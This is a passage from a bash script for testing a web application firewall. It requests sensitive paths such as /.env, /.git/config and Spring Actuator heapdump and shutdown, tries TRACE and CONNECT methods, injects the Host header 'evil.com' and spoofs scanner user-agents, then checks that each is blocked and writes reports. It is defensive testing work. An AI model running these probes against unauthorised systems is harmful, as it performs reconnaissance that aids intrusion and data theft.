    print_header "SENSITIVE ENDPOINTS"

    print_section "Kubernetes / Infrastructure probes"
    send_test "/healthz" "block" "/healthz" "endpoint-k8s"
    send_test "/healthz/" "block" "/healthz/ (trailing slash)" "endpoint-k8s"
    send_test "/readyz" "block" "/readyz" "endpoint-k8s"
    send_test "/livez" "block" "/livez" "endpoint-k8s"
    send_test "/health" "block" "/health" "endpoint-k8s"
    send_test "/ready" "block" "/ready" "endpoint-k8s"
    send_test "/ping" "block" "/ping" "endpoint-k8s"
    send_test "/status" "block" "/status" "endpoint-k8s"

    print_section "Metrics / Observability"
    send_test "/metrics" "block" "/metrics" "endpoint-metrics"
    send_test "/prometheus" "block" "/prometheus" "endpoint-metrics"
    send_test "/server-status" "block" "/server-status (Apache)" "endpoint-metrics"
    send_test "/nginx_status" "block" "/nginx_status" "endpoint-metrics"

    print_section "Debug / Profiling"
    send_test "/debug" "block" "/debug" "endpoint-debug"
    send_test "/debug/pprof" "block" "/debug/pprof (Go)" "endpoint-debug"
    send_test "/debug/pprof/heap" "block" "/debug/pprof/heap" "endpoint-debug"
    send_test "/pprof" "block" "/pprof" "endpoint-debug"
    send_test "/trace" "block" "/trace" "endpoint-debug"

    print_section "Spring Boot Actuator"
    send_test "/actuator" "block" "/actuator root" "endpoint-actuator"
    send_test "/actuator/env" "block" "/actuator/env (env vars!)" "endpoint-actuator"
    send_test "/actuator/heapdump" "block" "/actuator/heapdump (creds!)" "endpoint-actuator"
    send_test "/actuator/configprops" "block" "/actuator/configprops" "endpoint-actuator"
    send_test "/actuator/mappings" "block" "/actuator/mappings (routes)" "endpoint-actuator"
    send_test "/actuator/beans" "block" "/actuator/beans" "endpoint-actuator"
    send_test "/actuator/threaddump" "block" "/actuator/threaddump" "endpoint-actuator"
    send_test "/actuator/loggers" "block" "/actuator/loggers (writable!)" "endpoint-actuator"
    send_test "/actuator/shutdown" "block" "/actuator/shutdown (kill app!)" "endpoint-actuator"
    send_test "/actuator/health" "block" "/actuator/health" "endpoint-actuator"

    print_section "Job Queue / Worker UIs"
    send_test "/sidekiq" "block" "/sidekiq" "endpoint-jobs"
    send_test "/sidekiq/" "block" "/sidekiq/" "endpoint-jobs"
    send_test "/resque" "block" "/resque" "endpoint-jobs"
    send_test "/flower" "block" "/flower (Celery)" "endpoint-jobs"
    send_test "/bull-board" "block" "/bull-board" "endpoint-jobs"

    print_section "API Documentation"
    send_test "/swagger" "block" "/swagger" "endpoint-apidocs"
    send_test "/swagger-ui" "block" "/swagger-ui" "endpoint-apidocs"
    send_test "/swagger-ui/" "block" "/swagger-ui/" "endpoint-apidocs"
    send_test "/api-docs" "block" "/api-docs" "endpoint-apidocs"
    send_test "/graphiql" "block" "/graphiql" "endpoint-apidocs"

    print_section "Environment / Config / VCS leaks"
    send_test "/.env" "block" "/.env" "endpoint-config"
    send_test "/.env.production" "block" "/.env.production" "endpoint-config"
    send_test "/.env.local" "block" "/.env.local" "endpoint-config"
    send_test "/.git/config" "block" "/.git/config" "endpoint-config"
    send_test "/.git/HEAD" "block" "/.git/HEAD" "endpoint-config"
    send_test "/.svn/entries" "block" "/.svn/entries" "endpoint-config"
    send_test "/phpinfo" "block" "/phpinfo" "endpoint-config"
    send_test "/web.config" "block" "/web.config (IIS)" "endpoint-config"
    send_test "/.htaccess" "block" "/.htaccess" "endpoint-config"
    send_test "/.htpasswd" "block" "/.htpasswd" "endpoint-config"

    print_section "CMS / Framework Admin"
    send_test "/wp-admin" "block" "/wp-admin" "endpoint-cms"
    send_test "/wp-admin/" "block" "/wp-admin/" "endpoint-cms"
    send_test "/wp-login.php" "block" "/wp-login.php" "endpoint-cms"
    send_test "/xmlrpc.php" "block" "/xmlrpc.php (brute force)" "endpoint-cms"
    send_test "/wp-cron.php" "block" "/wp-cron.php (DDoS)" "endpoint-cms"

    print_section "Rails / Django internals"
    send_test "/rails/info" "block" "/rails/info" "endpoint-framework"
    send_test "/rails/mailers" "block" "/rails/mailers" "endpoint-framework"
    send_test "/django-admin" "block" "/django-admin" "endpoint-framework"

    print_section "Database / Cache Admin"
    send_test "/phpmyadmin" "block" "/phpmyadmin" "endpoint-db"
    send_test "/adminer" "block" "/adminer" "endpoint-db"

    print_section "False positives — MUST NOT block"
    send_test "/api/v1/health-records" "allow" "'health' in normal path" "endpoint-fp"
    send_test "/api/v1/users/status-update" "allow" "'status' in normal path" "endpoint-fp"
    send_test "/products/admin-panel-bracket" "allow" "'admin' substring" "endpoint-fp"
    send_test "/blog/debugging-tips" "allow" "'debug' in blog slug" "endpoint-fp"
    send_test "/api/metrics-dashboard" "allow" "'metrics' prefix of longer" "endpoint-fp"
    send_test "/users/flower-shop" "allow" "'flower' in unrelated path" "endpoint-fp"
    send_test "/docs/swagger-alternatives" "allow" "'swagger' prefix of longer" "endpoint-fp"
    send_test "/api/v2/ping-service" "allow" "'ping' prefix of longer" "endpoint-fp"
}

run_method_header_tests() {
    print_header "HTTP METHOD & HEADER ABUSE"

    print_section "Dangerous methods"
    send_test "/" "block" "TRACE method (XST risk)" "method-abuse" "TRACE"
    send_test "/" "block" "DELETE method on root" "method-abuse" "DELETE"
    send_test "/" "block" "CONNECT method (proxy abuse)" "method-abuse" "CONNECT"

    print_section "Host header injection"
    send_test "/" "block" "Host header injection: evil.com" "header-abuse" "GET" \
        -H "Host: evil.com"
    send_test "/" "block" "Host header: double host" "header-abuse" "GET" \
        -H "Host: legit.com" -H "X-Forwarded-Host: evil.com"

    print_section "User-Agent abuse"
    send_test "/" "block" "UA: sqlmap scanner" "ua-abuse" "GET" \
        -H "User-Agent: sqlmap/1.4"
    send_test "/" "block" "UA: nikto scanner" "ua-abuse" "GET" \
        -H "User-Agent: Nikto"
    send_test "/" "block" "UA: nmap scripting engine" "ua-abuse" "GET" \
        -H "User-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine)"
    send_test "/" "block" "UA: dirbuster" "ua-abuse" "GET" \
        -H "User-Agent: DirBuster-1.0-RC1"
    send_test "/" "block" "UA: gobuster" "ua-abuse" "GET" \
        -H "User-Agent: gobuster/3.1"
}

run_custom_payloads() {
    [[ -z "$CUSTOM_PAYLOADS" ]] && return

    print_header "CUSTOM PAYLOADS (from ${CUSTOM_PAYLOADS})"

    local line_num=0
    while IFS= read -r line || [[ -n "$line" ]]; do
        line_num=$((line_num + 1))
        # Skip empty lines and comments
        [[ -z "$line" || "$line" =~ ^# ]] && continue

        # Format: <path> <block|allow> [description]
        # Or just: <path>  (defaults to "block" expected)
        local path expect desc
        path=$(echo "$line" | awk '{print $1}')
        expect=$(echo "$line" | awk '{print $2}')
        desc=$(echo "$line" | cut -d' ' -f3-)

        [[ -z "$expect" ]] && expect="block"
        [[ -z "$desc" ]] && desc="Custom payload #${line_num}"

        send_test "$path" "$expect" "$desc" "custom"
    done < "$CUSTOM_PAYLOADS"
}

# =============================================================================
#  REPORT GENERATION
# =============================================================================

generate_html_report() {
    local report_file="waf_report_${TIMESTAMP}.html"

    # Build category stats for the report
    local category_rows=""
    for cat in $(echo "${!CATEGORY_TOTAL[@]}" | tr ' ' '\n' | sort); do
        local t=${CATEGORY_TOTAL[$cat]:-0}
        local p=${CATEGORY_PASS[$cat]:-0}
        local f=${CATEGORY_FAIL[$cat]:-0}
        local pct=0
        [[ $t -gt 0 ]] && pct=$(( (p * 100) / t ))
        local bar_color="#22c55e"
        [[ $pct -lt 80 ]] && bar_color="#f59e0b"
        [[ $pct -lt 50 ]] && bar_color="#ef4444"
        category_rows+="<tr><td>${cat}</td><td>${t}</td><td>${p}</td><td>${f}</td><td><div class=\"bar-bg\"><div class=\"bar\" style=\"width:${pct}%;background:${bar_color}\"></div></div></td><td>${pct}%</td></tr>"
    done

    # Build CSV rows as HTML table
    local csv_rows=""
    local first=1
    while IFS= read -r line; do
        [[ $first -eq 1 ]] && { first=0; continue; }
        # Parse CSV fields — handle quoted fields
        local result_class=""
        if echo "$line" | grep -q '"FAIL"'; then
            result_class="fail-row"
        elif echo "$line" | grep -q '"PASS"'; then
            result_class="pass-row"
        fi
        # Convert CSV to table row
        local row
        row=$(echo "$line" | sed 's/^"//;s/"$//;s/","/\&DELIM\&/g' | awk -F'&DELIM&' '{
            printf "<tr class=\"'"$result_class"'\">"
            for(i=1;i<=NF && i<=9;i++) printf "<td>%s</td>", $i
            printf "</tr>"
        }')
        csv_rows+="${row}"
    done < "$CSV_FILE"

    cat > "$report_file" << 'HTMLEOF'
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>WAF Security Scan Report</title>
<style>
    @import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;600;700&family=Space+Grotesk:wght@400;500;600;700&display=swap');

    :root {
        --bg: #0a0e17;
        --surface: #111827;
        --surface2: #1a2332;
        --border: #1e293b;
        --text: #e2e8f0;
        --text-dim: #64748b;
        --accent: #38bdf8;
        --green: #22c55e;
        --red: #ef4444;
        --amber: #f59e0b;
        --mono: 'JetBrains Mono', monospace;
        --sans: 'Space Grotesk', sans-serif;
    }

    * { margin: 0; padding: 0; box-sizing: border-box; }

    body {
        font-family: var(--sans);
        background: var(--bg);
        color: var(--text);
        line-height: 1.6;
        padding: 2rem;
    }

    .container { max-width: 1200px; margin: 0 auto; }

    h1 {
        font-size: 2rem;
        font-weight: 700;
        margin-bottom: 0.25rem;
        background: linear-gradient(135deg, var(--accent), #818cf8);
        -webkit-background-clip: text;
        -webkit-text-fill-color: transparent;
    }

    .subtitle {
        color: var(--text-dim);
        font-family: var(--mono);
        font-size: 0.85rem;
        margin-bottom: 2rem;
    }

    .stats-grid {
        display: grid;
        grid-template-columns: repeat(auto-fit, minmax(150px, 1fr));
        gap: 1rem;
        margin-bottom: 2rem;
    }

    .stat-card {
        background: var(--surface);
        border: 1px solid var(--border);
        border-radius: 12px;
        padding: 1.25rem;
        text-align: center;
    }

    .stat-card .value {
        font-family: var(--mono);
        font-size: 2rem;
        font-weight: 700;
    }

    .stat-card .label {
        color: var(--text-dim);
        font-size: 0.8rem;
        text-transform: uppercase;
        letter-spacing: 0.05em;
    }

    .stat-card.pass .value { color: var(--green); }
    .stat-card.fail .value { color: var(--red); }
    .stat-card.blocked .value { color: var(--accent); }
    .stat-card.accessible .value { color: var(--amber); }

    .section {
        background: var(--surface);
        border: 1px solid var(--border);
        border-radius: 12px;
        padding: 1.5rem;
        margin-bottom: 1.5rem;
    }

    .section h2 {
        font-size: 1.1rem;
        font-weight: 600;
        margin-bottom: 1rem;
        color: var(--accent);
    }

    table {
        width: 100%;
        border-collapse: collapse;
        font-size: 0.85rem;
    }

    th {
        text-align: left;
        padding: 0.6rem 0.8rem;
        border-bottom: 2px solid var(--border);
        color: var(--text-dim);
        font-weight: 600;
        text-transform: uppercase;
        font-size: 0.75rem;
        letter-spacing: 0.05em;
    }

    td {
        padding: 0.5rem 0.8rem;
        border-bottom: 1px solid var(--border);
        font-family: var(--mono);
        font-size: 0.78rem;
    }

    .fail-row { background: rgba(239, 68, 68, 0.08); }
    .fail-row td { color: #fca5a5; }
    .pass-row td { color: var(--text); }

    .bar-bg {
        width: 100px;
        height: 8px;
        background: var(--surface2);
        border-radius: 4px;
        overflow: hidden;
    }

    .bar {
        height: 100%;
        border-radius: 4px;
        transition: width 0.5s ease;
    }

    .waf-badge {
        display: inline-block;
        background: var(--surface2);
        border: 1px solid var(--border);
        border-radius: 6px;
        padding: 0.3rem 0.75rem;
        font-family: var(--mono);
        font-size: 0.85rem;
        color: var(--accent);
    }

    .detail-table-wrap {
        max-height: 600px;
        overflow-y: auto;
    }

    .detail-table-wrap::-webkit-scrollbar { width: 6px; }
    .detail-table-wrap::-webkit-scrollbar-track { background: var(--surface); }
    .detail-table-wrap::-webkit-scrollbar-thumb { background: var(--border); border-radius: 3px; }

    @media print {
        body { background: white; color: black; }
        .stat-card { border-color: #ccc; }
        .fail-row { background: #fff0f0; }
    }
</style>
</head>
<body>
<div class="container">
    <h1>WAF Security Scan Report</h1>
HTMLEOF

    cat >> "$report_file" << EOF
    <div class="subtitle">Target: ${TARGET} &nbsp;|&nbsp; ${TIMESTAMP} &nbsp;|&nbsp; WAF: <span class="waf-badge">${WAF_DETECTED}</span></div>

    <div class="stats-grid">
        <div class="stat-card"><div class="value">${TOTAL}</div><div class="label">Total Tests</div></div>
        <div class="stat-card pass"><div class="value">${PASS}</div><div class="label">Passed</div></div>
        <div class="stat-card fail"><div class="value">${FAIL}</div><div class="label">Failed</div></div>
        <div class="stat-card blocked"><div class="value">${BLOCKED}</div><div class="label">Blocked (403)</div></div>
        <div class="stat-card accessible"><div class="value">${ACCESSIBLE}</div><div class="label">Accessible</div></div>
        <div class="stat-card"><div class="value">${NOT_FOUND}</div><div class="label">Not Found</div></div>
    </div>

    <div class="section">
        <h2>Coverage by Category</h2>
        <table>
            <tr><th>Category</th><th>Total</th><th>Pass</th><th>Fail</th><th>Coverage</th><th>%</th></tr>
            ${category_rows}
        </table>
    </div>

    <div class="section">
        <h2>Detailed Results</h2>
        <div class="detail-table-wrap">
        <table>
            <tr><th>Category</th><th>Description</th><th>Expected</th><th>HTTP</th><th>Class</th><th>403?</th><th>Result</th><th>Time</th><th>Method</th></tr>
            ${csv_rows}
        </table>
        </div>
    </div>
</div>
</body>
</html>
EOF

    echo -e "    ${GREEN}HTML report: ${BOLD}${report_file}${NC}"
}

generate_markdown_report() {
    local report_file="waf_report_${TIMESTAMP}.md"

    {
        echo "# WAF Security Scan Report"
        echo ""
        echo "- **Target:** ${TARGET}"
        echo "- **Date:** $(date)"
        echo "- **WAF Detected:** ${WAF_DETECTED}"
        echo ""
        echo "## Summary"
        echo ""
        echo "| Metric | Count |"
        echo "|--------|------:|"
        echo "| Total Tests | ${TOTAL} |"
        echo "| Passed | ${PASS} |"
        echo "| Failed | ${FAIL} |"
        echo "| Blocked (403) | ${BLOCKED} |"
        echo "| Rejected (400/405/501) | ${REJECTED} |"
        echo "| Accessible (2xx/3xx) | ${ACCESSIBLE} |"
        echo "| Not Found (404) | ${NOT_FOUND} |"
        echo "| Server Error (5xx) | ${ERRORED} |"
        echo "| Timeout | ${TIMED_OUT} |"
        echo ""
        echo "## Coverage by Category"
        echo ""
        echo "| Category | Total | Pass | Fail | Coverage |"
        echo "|----------|------:|-----:|-----:|---------:|"

        for cat in $(echo "${!CATEGORY_TOTAL[@]}" | tr ' ' '\n' | sort); do
            local t=${CATEGORY_TOTAL[$cat]:-0}
            local p=${CATEGORY_PASS[$cat]:-0}
            local f=${CATEGORY_FAIL[$cat]:-0}
            local pct=0
            [[ $t -gt 0 ]] && pct=$(( (p * 100) / t ))
            echo "| ${cat} | ${t} | ${p} | ${f} | ${pct}% |"
        done

        echo ""
        echo "## Failed Tests (Action Required)"
        echo ""

        local has_fails=0
        while IFS= read -r line; do
            if echo "$line" | grep -q '"FAIL"'; then
                if [[ $has_fails -eq 0 ]]; then
                    echo "| Category | Description | Expected | HTTP | Classification |"
                    echo "|----------|-------------|----------|------|---------------|"
                    has_fails=1
                fi
                # Extract fields
                local cat desc exp code class
                cat=$(echo "$line" | sed 's/^"//;s/"$//;s/","/\n/g' | sed -n '1p')
                desc=$(echo "$line" | sed 's/^"//;s/"$//;s/","/\n/g' | sed -n '2p')
                exp=$(echo "$line" | sed 's/^"//;s/"$//;s/","/\n/g' | sed -n '3p')
                code=$(echo "$line" | sed 's/^"//;s/"$//;s/","/\n/g' | sed -n '4p')
                class=$(echo "$line" | sed 's/^"//;s/"$//;s/","/\n/g' | sed -n '5p')
                echo "| ${cat} | ${desc} | ${exp} | ${code} | ${class} |"
            fi
        done < "$CSV_FILE"

        [[ $has_fails -eq 0 ]] && echo "*All tests passed — no failures.*"

        echo ""
        echo "---"
        echo "*Generated by WAF Security Test Suite*"
    } > "$report_file"

    echo -e "    ${GREEN}Markdown report: ${BOLD}${report_file}${NC}"
}

# =============================================================================
#  MAIN EXECUTION
# =============================================================================

echo ""
echo -e "${BOLD}╔══════════════════════════════════════════════════════════════╗${NC}"
echo -e "${BOLD}║         WAF Security Test Suite — Vulnerability Scanner     ║${NC}"
echo -e "${BOLD}╚══════════════════════════════════════════════════════════════╝${NC}"
echo ""
echo -e "  Target:     ${BOLD}${TARGET}${NC}"
echo -e "  Delay:      ${DELAY_MIN}s - ${DELAY_MAX}s (random)"
echo -e "  Timeout:    ${TIMEOUT}s"
echo -e "  Verbosity:  $([ $VERBOSE -eq 1 ] && echo "verbose" || ([ $QUIET -eq 1 ] && echo "quiet" || echo "normal"))"
echo -e "  Report:     ${REPORT_FORMAT:-none (CSV always generated)}"
echo -e "  CSV log:    ${CSV_FILE}"
[[ -n "$CUSTOM_PAYLOADS" ]] && echo -e "  Payloads:   ${CUSTOM_PAYLOADS}"

# CSV header
echo '"category","description","expected","http_code","classification","is_403","result","time_ms","method","path","body_snippet"' > "$CSV_FILE"

# Connectivity check
echo ""
echo -n "  Connectivity check... "
check_code=$(curl -s -o /dev/null -w "%{http_code}" --max-time "$TIMEOUT" "${TARGET}/" 2>/dev/null || echo "000")
if [[ "$check_code" == "000" ]]; then
    echo -e "${RED}FAILED — cannot reach ${TARGET}${NC}"
    exit 1
fi
echo -e "${GREEN}OK${NC} (HTTP ${check_code})"

# Run phases
waf_fingerprint
baseline_detect

run_path_traversal_tests
run_lfi_tests
run_sqli_tests
run_xss_tests
run_cmdi_tests
run_sensitive_endpoint_tests
run_method_header_tests
run_custom_payloads

# Reports
if [[ -n "$REPORT_FORMAT" ]]; then
    print_header "GENERATING REPORTS"
    case "$REPORT_FORMAT" in
        html)     generate_html_report ;;
        markdown|md) generate_markdown_report ;;
        *)        echo -e "    ${RED}Unknown format: ${REPORT_FORMAT}${NC}" ;;
    esac
fi

# Summary
echo ""
echo -e "${BOLD}${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${BOLD}  RESULTS SUMMARY${NC}"
echo -e "${BOLD}${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""
echo -e "  ${BOLD}Test Results${NC}"
echo -e "    Total:       ${TOTAL}"
echo -e "    ${GREEN}Passed:      ${PASS}${NC}"
echo -e "    ${RED}Failed:      ${FAIL}${NC}"
echo ""
echo -e "  ${BOLD}Response Distribution${NC}"
echo -e "    Blocked (403):           ${BLOCKED}"
echo -e "    Rejected (400/405/501):  ${REJECTED}"
echo -e "    Accessible (2xx/3xx):    ${ACCESSIBLE}"
echo -e "    Not Found (404):         ${NOT_FOUND}"
echo -e "    Server Error (5xx):      ${ERRORED}"
echo -e "    Timeout:                 ${TIMED_OUT}"
echo ""
echo -e "  ${BOLD}Category Breakdown${NC}"
for cat in $(echo "${!CATEGORY_TOTAL[@]}" | tr ' ' '\n' | sort); do
    local t=${CATEGORY_TOTAL[$cat]:-0}
    local p=${CATEGORY_PASS[$cat]:-0}
    local f=${CATEGORY_FAIL[$cat]:-0}
    local pct=0
    [[ $t -gt 0 ]] && pct=$(( (p * 100) / t ))
    local color="$GREEN"
    [[ $pct -lt 80 ]] && color="$YELLOW"
    [[ $pct -lt 50 ]] && color="$RED"
    printf "    %-28s %3d tests  ${color}%3d%%%s\n" "$cat" "$t" "$pct" "$NC"
done
echo ""
echo -e "  ${BOLD}WAF Detected:${NC} ${WAF_DETECTED}"
echo -e "  ${BOLD}Baseline Avg:${NC} ${BASELINE_AVG_TIME}ms"
echo ""
echo -e "  ${BOLD}Files:${NC}"
echo -e "    CSV:      ${CSV_FILE}"
[[ "$REPORT_FORMAT" == "html" ]] && echo -e "    HTML:     waf_report_${TIMESTAMP}.html"
[[ "$REPORT_FORMAT" =~ ^(markdown|md)$ ]] && echo -e "    Markdown: waf_report_${TIMESTAMP}.md"
echo ""
echo -e "  ${YELLOW}Compare before/after:${NC}"
echo -e "  ${CYAN}  diff <(cut -d',' -f1-7 before.csv | sort) <(cut -d',' -f1-7 after.csv | sort)${NC}"
echo ""
